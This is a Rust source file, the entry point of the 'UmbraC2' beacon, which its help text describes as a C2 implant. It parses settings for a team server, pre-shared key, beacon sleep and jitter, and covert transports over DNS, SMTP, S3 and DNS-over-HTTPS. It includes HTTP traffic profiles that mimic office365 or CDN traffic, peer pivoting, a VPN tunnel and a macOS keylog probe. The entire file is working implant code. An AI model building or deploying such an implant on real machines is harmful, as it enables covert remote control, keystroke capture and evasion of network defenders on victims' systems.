//! UmbraC2 beacon entry point.
//!
//! Build-time configuration (env vars at `cargo build`):
//!   UMBRA_SERVER, UMBRA_PSK, UMBRA_AGENT_ID, UMBRA_TRANSPORT, UMBRA_SLEEP, UMBRA_JITTER
//!
//! The same variables can be supplied at runtime; flags below win over both.

use std::process::ExitCode;

use umbra_beacon::beacon::{Beacon, VERSION};
use umbra_beacon::config::{self, Config, Transport};
use umbra_beacon::{crypto, profile_http, upk, wire};

fn main() -> ExitCode {
    match run() {
        Ok(()) => ExitCode::SUCCESS,
        Err(msg) => {
            eprintln!("umbra-beacon: {msg}");
            ExitCode::FAILURE
        }
    }
}

fn run() -> Result<(), String> {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let mut cli = Cli::parse(&args)?;

    if cli.help {
        print_help();
        return Ok(());
    }
    if cli.version {
        println!("umbra-beacon {VERSION} (protocol umbra/v1)");
        return Ok(());
    }
    if cli.selftest {
        return selftest();
    }
    if cli.desktop_keylog_probe {
        return umbra_beacon::desktop::keylog_probe_once();
    }

    let mut cfg = Config::load()?;
    // Apply command line overrides on top of the environment.
    if let Some(v) = cli.server.take() {
        cfg.server = v;
    }
    if let Some(v) = cli.transport.take() {
        cfg.transport = match v.as_str() {
            "tcp" => Transport::Tcp,
            "http" => Transport::Http,
            "https" => Transport::Https,
            "dns" => Transport::Dns,
            "ws" | "websocket" => Transport::Ws,
            "smtp" | "mail" => Transport::Smtp,
            "s3" | "object" => Transport::S3,
            "doh" => Transport::Doh,
            other => return Err(format!("unknown transport {other:?}")),
        };
    }
    if let Some(v) = cli.http_path.take() {
        cfg.http_path = v;
    }
    if let Some(v) = cli.http_profile.take() {
        // A name is resolved against the built-ins here, so a typo fails at
        // startup instead of producing a beacon nobody can reach.  The
        // resolved *text* is stored, not the name: a build that ships with
        // `--http-profile office365` must not depend on the built-in list at
        // run time, or the same binary would change shape with an upgrade.
        cfg.http_profile = if v.contains(':') {
            v
        } else {
            let resolved = profile_http::resolve(&v, "")?;
            resolved.to_text()
        };
    }
    if let Some(v) = cli.agent_id.take() {
        cfg.agent_id = v;
    }
    if let Some(v) = cli.psk.take() {
        cfg.psk = config::hex_decode(&v).ok_or("--psk must be hex")?;
    }
    if cfg.psk.is_empty() {
        return Err(
            "no PSK: set UMBRA_PSK (or pass --psk) to the hex key from `umbra-server -gen-psk`"
                .to_string(),
        );
    }
    if let Some(v) = cli.sleep {
        cfg.sleep = v;
    }
    if let Some(v) = cli.jitter {
        cfg.jitter = v;
    }
    if let Some(v) = cli.peer_listen.take() {
        cfg.peer_listen = v;
    }
    if let Some(v) = cli.vpn_addr.take() {
        cfg.vpn_addr = v;
    }
    if let Some(v) = cli.smtp_addr.take() {
        cfg.smtp_addr = v;
    }
    if let Some(v) = cli.pop3_addr.take() {
        cfg.pop3_addr = v;
    }
    if let Some(v) = cli.s3_endpoint.take() {
        cfg.s3_endpoint = v;
    }
    if cli.verbose {
        cfg.verbose = true;
    }

    if cli.check {
        println!("server      : {}", cfg.server);
        println!("transport   : {:?}", cfg.transport);
        println!("http_path   : {}", cfg.http_path);
        if !cfg.http_profile.is_empty() {
            match profile_http::resolve("", &cfg.http_profile) {
                Ok(p) => {
                    let d = p.describe();
                    println!(
                        "http profile: {} -- {} {} encoded as {}, {} header(s)",
                        d["name"], d["method"], d["uri"], d["encode"], d["headers"]
                    );
                }
                Err(e) => println!("http profile: REFUSED ({e})"),
            }
        }
        println!("agent_id    : {}", cfg.agent_id);
        println!(
            "psk         : {} bytes (sha256 fingerprint {})",
            cfg.psk.len(),
            fingerprint(&cfg.psk)
        );
        println!("sleep/jitter: {}s / {}%", cfg.sleep, cfg.jitter);
        println!(
            "peer listen: {}",
            if cfg.peer_listen.is_empty() {
                "off".to_string()
            } else {
                cfg.peer_listen.clone()
            }
        );
        println!("suites      : {:?}", crypto::supported_suites());
        return Ok(());
    }

    if cfg.verbose {
        eprintln!(
            "[umbra] beacon {VERSION} -> {} ({:?}), agent {}",
            cfg.server, cfg.transport, cfg.agent_id
        );
    }

    let mut beacon = Beacon::new(cfg);
    if let Some(addr) = cli.peer_connect.take() {
        let (host, port) = match addr.rsplit_once(':') {
            Some((h, p)) => (h.to_string(), p.parse::<u16>().unwrap_or(0)),
            None => (addr.clone(), 0),
        };
        if port == 0 {
            return Err("--peer-connect needs a host:port".to_string());
        }
        let psk = beacon.cfg.psk.clone();
        let agent_id = beacon.cfg.agent_id.clone();
        let verbose = beacon.cfg.verbose;
        std::thread::spawn(move || {
            // The peer link is an extra road, not the only one: when it
            // cannot be established, the server carries the traffic.
            loop {
                let target = umbra_beacon::config::host_port(&host, port);
                if let Err(e) =
                    umbra_beacon::tunnel::connect_peer(&host, port, &psk, &agent_id, verbose)
                {
                    if verbose {
                        eprintln!(
                            "[umbra] the peer link to {target} is down ({e}); the server carries the traffic"
                        );
                    }
                }
                std::thread::sleep(std::time::Duration::from_secs(30));
            }
        });
    }
    beacon.run(cli.cycles)?;
    Ok(())
}

fn fingerprint(psk: &[u8]) -> String {
    let digest = crypto::sha256(psk);
    config::hex_encode(&digest[..6])
}

/// Quick offline sanity check: encode/decode, AEAD roundtrip, frame roundtrip.
fn selftest() -> Result<(), String> {
    let value = upk::map(vec![
        ("s", upk::s("şifreli")),
        ("n", upk::u(300)),
        ("neg", upk::i(-1)),
        ("b", upk::bin(&[0, 1, 0xfe])),
    ]);
    let encoded = upk::encode(&value).map_err(|e| e.to_string())?;
    let decoded = upk::decode_exact(&encoded).map_err(|e| e.to_string())?;
    if decoded != value {
        return Err("upk roundtrip mismatch".into());
    }

    let mut client =
        umbra_beacon::session::Session::from_bootstrap(&[9u8; 32], wire::SUITE_AES256_GCM, false)
            .map_err(|e| e.to_string())?;
    let mut server =
        umbra_beacon::session::Session::from_bootstrap(&[9u8; 32], wire::SUITE_AES256_GCM, true)
            .map_err(|e| e.to_string())?;
    let frame = client
        .seal_value(wire::MSG_CHECKIN, &value)
        .map_err(|e| e.to_string())?;
    let (t, v) = server.open_value(&frame).map_err(|e| e.to_string())?;
    if t != wire::MSG_CHECKIN || v != value {
        return Err("session roundtrip mismatch".into());
    }
    if server.open(&frame).is_ok() {
        return Err("replay was accepted".into());
    }
    println!("selftest: ok (upk, aead, session, replay protection)");

    // The protocol half above is the same everywhere.  The desktop half is the
    // part a cross-compile cannot check: it is behind a cfg, it links
    // frameworks that only exist on the target, and it calls tools of the
    // system.  Printing what each capability actually did is what makes
    // `--selftest` on a real mac worth running -- and what makes CI able to
    // assert on it instead of on a compile result.
    println!("desktop: {}", std::env::consts::OS);
    for probe in umbra_beacon::desktop::probe() {
        println!("  {}", probe.line());
    }
    Ok(())
}

struct Cli {
    server: Option<String>,
    transport: Option<String>,
    /// The SMTP server of the mail transport.
    smtp_addr: Option<String>,
    /// The POP3 server of the mail transport.
    pop3_addr: Option<String>,
    /// The endpoint of the object store.
    s3_endpoint: Option<String>,
    http_path: Option<String>,
    /// A traffic profile by name (`stock`, `office365`, `cdn`, `health`) or as
    /// inline directives. Empty keeps the stock shape.
    http_profile: Option<String>,
    agent_id: Option<String>,
    psk: Option<String>,
    sleep: Option<u64>,
    jitter: Option<u32>,
    cycles: Option<u64>,
    peer_listen: Option<String>,
    vpn_addr: Option<String>,
    peer_connect: Option<String>,
    verbose: bool,
    check: bool,
    selftest: bool,
    desktop_keylog_probe: bool,
    version: bool,
    help: bool,
}

impl Cli {
    fn parse(args: &[String]) -> Result<Cli, String> {
        let mut cli = Cli {
            server: None,
            transport: None,
            smtp_addr: None,
            pop3_addr: None,
            s3_endpoint: None,
            http_path: None,
            http_profile: None,
            agent_id: None,
            psk: None,
            sleep: None,
            jitter: None,
            cycles: None,
            peer_listen: None,
            vpn_addr: None,
            peer_connect: None,
            verbose: false,
            check: false,
            selftest: false,
            desktop_keylog_probe: false,
            version: false,
            help: false,
        };
        let mut i = 0;
        while i < args.len() {
            let a = args[i].as_str();
            let mut next = |i: &mut usize| -> Result<String, String> {
                *i += 1;
                args.get(*i)
                    .cloned()
                    .ok_or_else(|| format!("{a} needs a value"))
            };
            match a {
                "--server" | "-s" => cli.server = Some(next(&mut i)?),
                "--transport" | "-t" => cli.transport = Some(next(&mut i)?.to_ascii_lowercase()),
                "--smtp" => cli.smtp_addr = Some(next(&mut i)?),
                "--pop3" => cli.pop3_addr = Some(next(&mut i)?),
                "--s3" => cli.s3_endpoint = Some(next(&mut i)?),
                "--http-path" => cli.http_path = Some(next(&mut i)?),
                "--http-profile" => cli.http_profile = Some(next(&mut i)?),
                "--agent-id" | "-i" => cli.agent_id = Some(next(&mut i)?),
                "--psk" | "-k" => cli.psk = Some(next(&mut i)?),
                "--sleep" => {
                    cli.sleep = Some(next(&mut i)?.parse().map_err(|_| "--sleep: integer")?)
                }
                "--jitter" => {
                    cli.jitter = Some(next(&mut i)?.parse().map_err(|_| "--jitter: integer")?)
                }
                "--cycles" => {
                    cli.cycles = Some(next(&mut i)?.parse().map_err(|_| "--cycles: integer")?)
                }
                "--peer-listen" => cli.peer_listen = Some(next(&mut i)?),
                "--vpn" => cli.vpn_addr = Some(next(&mut i)?),
                "--peer-connect" => cli.peer_connect = Some(next(&mut i)?),
                "--once" => cli.cycles = Some(1),
                "--verbose" | "-v" => cli.verbose = true,
                "--check" => cli.check = true,
                "--selftest" => cli.selftest = true,
                // Internal: the macOS desktop probe re-invokes the
                // binary with this so a tap opened on a headless
                // host cannot take the parent selftest down.
                "--desktop-keylog-probe" => cli.desktop_keylog_probe = true,
                "--version" | "-V" => cli.version = true,
                "--help" | "-h" => cli.help = true,
                other => return Err(format!("unknown argument {other:?} (try --help)")),
            }
            i += 1;
        }
        Ok(cli)
    }
}

fn print_help() {
    println!(
        "umbra-beacon {VERSION} -- UmbraC2 implant (protocol umbra/v1)

USAGE:
    umbra-beacon [OPTIONS]

OPTIONS:
    -s, --server <host:port>   team server (default: compiled-in, 127.0.0.1:4001)
    -t, --transport <tcp|http|https|dns|ws|smtp|s3|doh> transport to use (default: compiled-in, tcp)
    --smtp <host:port>        the SMTP server of the mail transport
    --pop3 <host:port>        the POP3 server of the mail transport
    --s3 <host:port>          the endpoint of the object store
        --http-path <path>     HTTP beacon path (default /api/v1/beacon)
        --http-profile <p>     HTTP traffic profile: stock, office365, cdn,
                               media, bundle, health, or inline directives
                               (uri/encode/...)
    -i, --agent-id <id>        agent identity shown to operators
    -k, --psk <hex>            pre-shared key (default: compiled-in)
        --sleep <seconds>      base beacon interval
        --jitter <percent>     jitter percentage (0-90)
        --cycles <n>           stop after n beacon cycles
        --once                 same as --cycles 1
        --vpn <addr>           the endpoint of the layer-3 tunnel (a UDP address
                               of its own)
        --peer-listen <addr>   serve the peer link on this address (a pivot can be
                               chained through this host); the address is reported
                               to the server
        --peer-connect <host:port>
                               dial a peer beacon and carry the pivot over it;
                               the server is the fallback when the link is down
    -v, --verbose              log to stderr
        --check                print the effective configuration and exit
        --selftest             run offline protocol self-tests
    -V, --version              print version
    -h, --help                 print this help

ENVIRONMENT (also usable at build time to bake defaults in):
    UMBRA_SERVER UMBRA_PSK UMBRA_AGENT_ID UMBRA_TRANSPORT
    UMBRA_SLEEP UMBRA_JITTER UMBRA_HTTP_PATH UMBRA_VERBOSE UMBRA_PEER_LISTEN"
    );
}
